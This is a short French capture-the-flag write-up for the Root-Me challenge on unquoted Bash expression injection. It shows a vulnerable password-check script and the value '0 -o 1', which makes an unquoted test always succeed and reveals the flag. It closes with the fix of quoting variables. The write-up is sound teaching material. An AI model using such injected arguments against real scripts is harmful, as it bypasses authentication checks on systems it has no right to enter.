# [Root-Me] App - Script — Bash - unquoted expression injection

---

## 1. Analyse du code / comportement

```bash
    #!/bin/bash
     
    #PATH=$(/usr/bin/getconf PATH || /bin/kill $$)
    PATH="/bin:/usr/bin"
     
    PASS=$(cat .passwd)
     
    if test -z "${1}"; then
        echo "USAGE : $0 [password]"
        exit 1
    fi
     
    if test $PASS -eq ${1} 2>/dev/null; then
        echo "Well done you can validate the challenge with : $PASS"
    else
        echo "Try again ,-)"
    fi
     
    exit 0

```

Pour le coup, la faille m'a directement sauté aux yeux puisque lorsque j'ai étudié le Bash on m'a répeter l'importance de quoter nos variables.

---

## 2. Exploitation de la faille.

Comme dans d'autres exercices, il existe un wrapper pour avoir les droits adéquats.

```bash
app-script-ch16@challenge02:~$ ./wrapper "0 -o 1"
Well done you can validate the challenge with : ***************
```
Lorsqu'on ne quote pas les variables, le bash découpe le contenu de la variable en plusieurs arguments avant d'appeler test et de les lui donner, en ajoutant ce petit bout "0 -o 1" la commande est lue comme :  if test $PASS -eq 0 -o 1 ${1} 2>/dev/null; then

Ce qui est executé comme tel : ( $PASS = 0) OR 1 donc toujours positif.

---

## 3. Solution

Ne jamais laisser ses variables unquotés, ne jamais faire confiance à l'entrée utilisateur.

---
